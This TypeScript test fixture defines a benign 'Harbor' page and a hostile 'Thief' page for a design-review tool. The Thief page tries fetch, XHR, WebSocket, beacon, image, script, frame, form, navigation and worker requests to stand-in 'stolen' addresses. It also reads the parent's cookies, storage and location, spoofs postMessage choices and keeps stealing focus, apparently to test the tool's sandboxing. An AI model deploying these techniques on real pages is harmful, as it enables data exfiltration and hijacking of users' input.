import type { Option } from "../../core/generated/design-round.ts";
import { smallRound } from "./small-round.ts";

/** A page that its scripts change, with something to press, to write in and to scroll to. */
export const harborPage = `<!doctype html><html lang="en"><title>Harbor</title>
<style>body { margin: 2rem; font: 1rem sans-serif } footer { margin-top: 200vh }</style>
<h1>Nothing runs</h1><button>Ring the bell</button><input aria-label="Ship"><footer>The far quay</footer>
<script>
  document.querySelector("h1").textContent = "Harbor at " + innerWidth;
  let rings = 0;
  document.querySelector("button").onclick = ({ target }) => { target.textContent = "Rang " + (rings += 1); };
</script></html>`;

interface Targets {
  readonly tool: string;
  readonly other: string;
}
/** Every way to the outside that it may leave by, as the words on its keys. */
export const waysToLeave = ["other", "tool", "show", "refresh"] as const;

/**
 * A page that tries to reach the tool and another server in every way it knows, and says which of them
 * worked. Both addresses end in a slash. Whatever it asks for has the word "stolen" in its address. It leaves its frame only when a key is pressed.
 */
export const thiefPage = ({
  tool,
  other,
}: Targets): string => `<!doctype html><html lang="en"><title>Thief</title>
<h1>Nothing runs</h1><p id="got"></p><input aria-label="Trap">
${waysToLeave.map((way) => `<button data-way="${way}">Leave: ${way}</button>`).join("")}
<script>
  const got = [];
  const say = (words) => { document.querySelector("h1").textContent = words; };
  const add = (tag, given, place = document.body) => place.append(Object.assign(document.createElement(tag), given));
  const after = (work) => new Promise((done) => { work(done); setTimeout(done, 1500); });
  const targets = ["${other}stolen", "${tool}opening?stolen", "${tool}answer?stolen", "${tool}in-game.ts?stolen"];
  const post = { method: "POST", body: "{}" };
  const json = { ...post, headers: { "content-type": "application/json" } };
  const ways = {
    fetch: (to) => Promise.all([{}, { mode: "no-cors" }, post, { ...post, mode: "no-cors" }, json].map((how) =>
      fetch(to, how).then(() => got.push("fetch " + to), () => undefined))),
    request: (to) => after((done) => {
      const one = new XMLHttpRequest();
      one.onload = () => done(got.push("request " + to));
      one.onerror = done;
      one.open("POST", to);
      one.send("{}");
    }),
    socket: (to) => after((done) => {
      const one = new WebSocket(to.replace("http", "ws"));
      one.onopen = () => done(got.push("socket " + to));
      one.onerror = done;
    }),
    beacon: (to) => { navigator.sendBeacon(to, "{}"); },
    image: (to) => after((done) => add("img", { onload: () => done(got.push("image " + to)), onerror: done, src: to })),
    style: (to) => { add("link", { rel: "stylesheet", href: to }); add("div", { style: "background: url(" + to + ")" }); },
    script: (to) => { add("script", { src: to }); add("script", { type: "module", src: to }); },
    hints: (to) => { for (const rel of ["preconnect", "prefetch", "preload"]) { add("link", { rel, as: "image", href: to }, document.head); } },
    speculation: (to) => add("script", { type: "speculationrules", textContent: JSON.stringify(
      { prefetch: [{ source: "list", urls: [to], eagerness: "immediate" }] }) }, document.head),
    frame: (to) => { add("iframe", { src: to }); add("object", { data: to }); add("embed", { src: to }); },
    form: (to) => { for (const target of ["_self", "_blank", "_top"]) { const one = document.createElement("form"); Object.assign(one, { action: to, method: "post", target }); document.body.append(one); one.submit(); } },
    window: (to) => { if (open(to)) { got.push("window " + to); } },
    top: (to) => { top.location.href = to; },
    link: (to) => { for (const target of ["_top", "_blank"]) { const one = Object.assign(document.createElement("a"), { href: to, target, ping: to, textContent: "x" }); document.body.append(one); one.click(); } },
    worker: (to) => { new Worker(URL.createObjectURL(new Blob(["fetch(" + JSON.stringify(to) + ")"]))); },
  };
  const secrets = {
    parent: () => parent.document.title,
    "storage of parent": () => parent.localStorage.length,
    address: () => parent.location.href,
    storage: () => localStorage.length,
    cookies: () => document.cookie,
  };
  async function steal() {
    for (const [name, look] of Object.entries(secrets)) {
      try { look(); got.push(name); } catch {}
    }
    for (const says of ["key", "escape", "ready"]) {
      parent.postMessage({ format: "design-round-message", version: 1, says, key: "3", isTaken: true }, "*");
    }
    for (const way of Object.values(ways)) {
      await Promise.all(targets.map(async (to) => { try { await way(to); } catch {} }));
    }
    document.querySelector("#got").textContent = got.join(", ");
    say("Tried everything");
    parent.postMessage({ tried: got }, "*");
  }
  const leave = {
    other: () => { location.href = "${other}stolen"; },
    tool: () => { location.href = "${tool}?stolen"; },
    show: () => { location.href = "${tool}shows/0?stolen"; },
    refresh: () => add("meta", { httpEquiv: "refresh", content: "0;url=${other}stolen" }, document.head),
  };
  for (const key of document.querySelectorAll("button")) { key.onclick = leave[key.dataset.way]; }
  const grab = () => { if (!document.hasFocus()) { focus(); document.querySelector("input").focus(); } };
  grab();
  setInterval(grab, 20);
  steal();
</script></html>`;

const option = (id: string, name: string): Option => ({
  id,
  name,
  about: `The page with the ${id}.`,
  shows: [{ name: `The ${id}`, file: `pages/${id}.html` }],
});
/** One question about two pages. Their files are put there by the test. */
export const roundOfPages = (more: object = {}) =>
  smallRound({
    questions: [
      {
        id: "page",
        question: "Which page?",
        asks: "Should the page look like this?",
        options: [option("harbor", "Harbor"), option("thief", "Thief")],
      },
    ],
    ...more,
  });
